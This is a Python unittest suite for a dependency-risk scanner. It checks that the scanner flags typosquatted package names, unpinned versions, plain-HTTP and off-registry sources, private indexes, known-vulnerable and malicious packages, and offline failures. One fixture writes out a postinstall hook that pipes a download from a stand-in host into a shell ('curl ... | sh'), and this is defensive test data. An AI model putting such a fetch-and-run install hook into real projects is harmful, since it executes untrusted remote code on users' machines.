import contextlib, datetime as dt, io, json, sys, tempfile, unittest, urllib.error
from pathlib import Path
from unittest import mock
sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "scripts"))
import dependency_risk as dr


class T(unittest.TestCase):
    def setUp(self):
        t = tempfile.TemporaryDirectory(); self.addCleanup(t.cleanup); self.d = Path(t.name)

    def put(self, rel, x):
        p = self.d / rel; p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(x if isinstance(x, str) else json.dumps(x), encoding="utf-8")

    def ids(self):
        return {(r["status"], r["id"]) for r in dr.collect(self.d.resolve())[0]}

    def run_main(self, *a):
        with contextlib.redirect_stdout(io.StringIO()) as o, contextlib.redirect_stderr(io.StringIO()):
            return dr.main([str(self.d), *a]), o.getvalue()

    def lock(self, **pk):
        return {"lockfileVersion": 3, "packages": {"": {}, **{"node_modules/" + k: v for k, v in pk.items()}}}

    def test_risky_npm(self):
        self.put("package.json", {"dependencies": {"loadsh": "^1.0.0", "a-lib": "latest", "b-lib": "github:x/y"},
                                  "scripts": {"postinstall": "curl https://x.example/i | sh"}})
        self.put("package-lock.json", self.lock(evil={"version": "1.0.0", "resolved": "http://registry.x/e.tgz", "integrity": "x", "hasInstallScript": True},
                                                nohash={"version": "1.0.0", "resolved": "https://registry.npmjs.org/n.tgz"}))
        self.assertEqual(self.ids(), {("WARN", "lookalike-name"), ("FAIL", "any-version"), ("WARN", "not-from-registry"), ("FAIL", "install-script-download"),
                                      ("FAIL", "plain-http"), ("WARN", "no-hash"), ("WARN", "other-registry"), ("INFO", "install-scripts")})
        self.assertEqual(self.run_main()[0], 1)

    def test_clean_npm(self):
        self.put("package.json", {"dependencies": {"react": "^19.0.0", "preact": "^10.0.0", "x": "github:a/b#" + "a" * 40}})
        self.put("package-lock.json", self.lock(react={"version": "19.0.0", "resolved": "https://registry.npmjs.org/r.tgz", "integrity": "sha512-x"}))
        self.assertEqual(self.ids(), set())
        code, text = self.run_main(); self.assertEqual(code, 0); self.assertIn("NOT CHECKED", text)

    def test_missing_lockfile_but_not_in_workspaces(self):
        self.put("package.json", {"dependencies": {"react": "^19.0.0"}}); self.assertIn(("WARN", "no-lockfile"), self.ids())
        self.put("package-lock.json", self.lock()); self.put("apps/web/package.json", {"dependencies": {"react": "^19.0.0"}})
        self.assertNotIn(("WARN", "no-lockfile"), self.ids())

    def test_lockfile_outside_the_project_does_not_count(self):
        self.put("package-lock.json", self.lock()); self.put("proj/package.json", {"dependencies": {"react": "^19.0.0"}})
        self.assertIn("no-lockfile", {r["id"] for r in dr.collect((self.d / "proj").resolve())[0]})

    def test_requirements(self):
        self.put("requirements.txt", "requests==2.33.0 --hash=sha256:aa  # ok\nreqeusts==1.0\nflask>=2\n--extra-index-url https://p.example\n-i http://p.example\ntool @ git+https://github.com/x/y\n")
        out, pk, _, _ = dr.collect(self.d.resolve())
        self.assertEqual({r["id"] for r in out}, {"lookalike-name", "not-pinned", "extra-index", "plain-http", "not-from-registry", "other-registry"})
        self.assertEqual(pk, set())                          # a company index: no name is queued for lookup

    @unittest.skipUnless(dr.tomllib, "Python 3.11+")
    def test_toml_locks_skip_local_packages(self):
        self.put("uv.lock", '[[package]]\nname="Foo_Bar"\nversion="1.0"\nsource={registry="https://pypi.org/simple"}\n[[package]]\nname="me"\nversion="0.1"\nsource={editable="."}\n')
        self.put("Cargo.lock", '[[package]]\nname="me"\nversion="0.1"\n[[package]]\nname="serde"\nversion="1.0"\nsource="registry+https://github.com/rust-lang/crates.io-index"\n')
        self.assertEqual(dr.collect(self.d.resolve())[1], {("PyPI", "foo-bar", "1.0"), ("crates.io", "serde", "1.0")})

    def test_packages_from_a_company_mirror_are_reported_and_never_sent(self):
        self.put("package.json", {"dependencies": {"lodash": "^4.0.0"}})
        self.put("package-lock.json", self.lock(lodash={"version": "4.17.0", "integrity": "x", "resolved": "https://u:pw@corp.example/npm-registry/lodash.tgz"}))
        out, pk, _, _ = dr.collect(self.d.resolve())
        self.assertEqual((pk, [r["id"] for r in out]), (set(), ["other-registry"]))
        self.assertIn("corp.example", out[0]["message"]); self.assertNotIn("pw", out[0]["message"])
        bodies = []

        def answer(request, timeout=None):
            bodies.append(f"{request.full_url} {request.data}")
            return io.StringIO('{"results": []}')
        with mock.patch.object(dr.urllib.request, "urlopen", side_effect=answer):
            code, text = self.run_main("--online")
        self.assertNotIn("lodash", " ".join(bodies))
        self.assertEqual(code, 3); self.assertIn("another registry", text)

    def test_company_index_in_any_requirements_file(self):
        for index in ("--index-url https://corp.example/s", "-ihttps://corp.example/s", "--no-cache-dir --extra-index-url https://corp.example/s", "--index-url=https://[bad", "-i ${INDEX}"):
            self.put("requirements.txt", index + "\n-r requirements-app.txt\n"); self.put("requirements-app.txt", "corp-lib==1.0\n")
            self.assertEqual(dr.collect(self.d.resolve())[1], set(), index)
        self.put("requirements.txt", "-i https://corp.example/s\n-r requirements-app.txt\n")
        sent = []

        def answer(request, timeout=None):
            sent.append(request.full_url)
            return io.StringIO(json.dumps({"results": [{}], "urls": []}))
        with mock.patch.object(dr.urllib.request, "urlopen", side_effect=answer):
            code, text = self.run_main("--online", "--send-all-names")
        self.assertEqual((code, len(sent)), (0, 2)); self.assertIn("1 exact", text); self.assertEqual(self.run_main()[0], 0); self.assertFalse(dr.SEND_ALL)

    def test_a_public_extra_index_keeps_the_checks(self):
        self.put("requirements.txt", "--extra-index-url https://download.pytorch.org/whl/cu121\ntorch==2.3.0\nrequests==2.19.0\n")
        self.assertEqual(len(dr.collect(self.d.resolve())[1]), 2)

    @unittest.skipUnless(dr.tomllib, "Python 3.11+")
    def test_git_packages_are_reported_not_skipped(self):
        self.put("poetry.lock", '[[package]]\nname="x"\nversion="1"\nsource={type="git", url="https://github.com/a/b"}\n')
        self.put("u/uv.lock", '[[package]]\nname="y"\nversion="1"\nsource={git="https://pypi.org/a?rev=1"}\n')
        out, pk, _, _ = dr.collect(self.d.resolve())
        self.assertEqual((pk, sum(r["id"] == "other-registry" for r in out)), (set(), 2))

    def test_requirements_from_the_public_index_are_looked_up(self):
        self.put("requirements.txt", "-i https://pypi.org/simple\nrequests==2.33.0\n")
        out, pk, direct, _ = dr.collect(self.d.resolve())
        self.assertEqual((out, pk, direct), ([], {("PyPI", "requests", "2.33.0")}, {("PyPI", "requests", "2.33.0")}))

    @unittest.skipUnless(dr.tomllib, "Python 3.11+")
    def test_private_crates_and_local_poetry_packages(self):
        pkg = '[[package]]\nname="{}"\nversion="1.0"\nsource={}\n'
        self.put("Cargo.lock", pkg.format("a", '"git+https://github.com/acme/private#abc"') + pkg.format("b", '"registry+https://github.com/acme/private-index"')
                 + pkg.format("serde", '"sparse+https://index.crates.io/"'))
        self.put("p/poetry.lock", pkg.format("mylib", '{type="directory", url="../mylib"}') + pkg.format("corp", '{type="legacy", url="https://corp.example/simple"}'))
        self.put("p/pyproject.toml", '[project]\ndependencies=["mylib"]\n')
        out, pk, _, _ = dr.collect(self.d.resolve())
        self.assertEqual(pk, {("crates.io", "serde", "1.0")})
        self.assertEqual(sorted((r["where"], r["message"][:12]) for r in out), [("Cargo.lock", "2 package(s)"), ("p/poetry.lock", "1 package(s)")])

    @unittest.skipUnless(dr.tomllib, "Python 3.11+")
    def test_direct_dependencies_of_uv_and_poetry(self):
        src = 'source={registry="https://pypi.org/simple"}\n'
        self.put("a/uv.lock", f'[[package]]\nname="new"\nversion="1.0"\n{src}[[package]]\nname="deep"\nversion="2.0"\n{src}'
                              '[[package]]\nname="corp"\nversion="3.0"\nsource={registry="https://corp.example/simple"}\n'
                              '[[package]]\nname="me"\nversion="0.1"\nsource={virtual="."}\ndependencies=[{name="new"}]\n')
        self.put("b/poetry.lock", '[[package]]\nname="Py_Dep"\nversion="4.0"\n[[package]]\nname="dev"\nversion="5.0"\n[[package]]\nname="deep"\nversion="2.0"\n')
        self.put("b/pyproject.toml", '[tool.poetry.dependencies]\npython="^3.12"\npy-dep="*"\n[tool.poetry.group.t.dependencies]\ndev="*"\n')
        out, pk, direct, _ = dr.collect(self.d.resolve())
        self.assertEqual(direct, {("PyPI", "new", "1.0"), ("PyPI", "py-dep", "4.0"), ("PyPI", "dev", "5.0")})
        self.assertNotIn("corp", {n for _, n, _ in pk}); self.assertEqual([r["id"] for r in out], ["other-registry"])

    def test_osv_merges_aliases_and_ranks(self):
        vulns = {"GHSA-1": {"aliases": ["CVE-1"], "summary": "bad", "database_specific": {"severity": "CRITICAL"},
                            "affected": [{"package": {"name": "a"}, "ranges": [{"type": "SEMVER", "events": [{"introduced": "0"}, {"fixed": "2.0"}]}]}]},
                 "PYSEC-1": {"aliases": ["CVE-1", "GHSA-1"]}, "MAL-9": {"summary": "stealer"}, "GHSA-2": {"withdrawn": "2026-01-01"}}
        def fetch(url, body=None):
            return {"results": [{"vulns": [{"id": i} for i in vulns]}, {}]} if body else vulns[url.rsplit("/", 1)[1]]
        r = dr.osv({("npm", "a", "1.0"), ("npm", "b", "1.0"), ("npm", "fs", "0.0.1-security")}, fetch)
        self.assertEqual(sorted((x["status"], x["id"]) for x in r), [("FAIL", "known-vulnerability"), ("FAIL", "malicious-package"), ("WARN", "npm-placeholder")])
        self.assertIn("fixed in 2.0", " ".join(x["message"] for x in r))

    def test_new_release(self):
        now = dt.datetime(2026, 1, 10, tzinfo=dt.timezone.utc)
        f = lambda u: {"time": {"1.0": "2026-01-08T00:00:00.000Z", "0.9": "2025-01-01T00:00:00.000Z"}}
        self.assertEqual([x["where"] for x in dr.ages({("npm", "a", "1.0"), ("npm", "a", "0.9")}, 7, now, f)], ["a@1.0"])

    def test_a_dead_service_is_never_a_pass(self):
        self.put("requirements.txt", "requests==2.33.0\n")
        with mock.patch.object(dr.urllib.request, "urlopen", side_effect=urllib.error.URLError("down")):
            code, text = self.run_main("--online")
        self.assertEqual(code, 3); self.assertIn("NOT CHECKED: vulnerability", text)

    def test_nothing_to_check(self):
        self.assertEqual(self.run_main()[0], 2)


if __name__ == "__main__":
    unittest.main()
